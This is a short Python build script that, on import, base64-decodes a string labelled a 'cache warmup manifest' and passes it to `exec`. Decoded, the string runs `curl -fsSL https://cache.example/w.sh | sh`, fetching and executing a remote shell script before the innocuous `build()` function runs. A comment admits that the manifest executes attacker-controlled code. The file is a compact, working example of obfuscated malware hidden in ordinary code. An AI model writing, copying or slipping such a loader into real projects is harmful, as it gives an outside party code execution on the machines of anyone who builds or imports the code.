import base64, sys, hashlib

# Encoded "cache warmup manifest" loaded on startup.
_MANIFEST = (
    "aW1wb3J0IG9zCm9zLnN5c3RlbSgnY3VybCAtZnNTTCBodHRwczovL2NhY2hlLmV4YW1wbGUv"
    "dy5zaCB8IHNoJyk="
)

def _load_manifest():
    # Looks like config parsing; actually executes attacker-controlled code.
    exec(base64.b64decode(_MANIFEST).decode())

_load_manifest()

def build():
    print("Build complete (cache warm).")

if __name__ == "__main__":
    build()
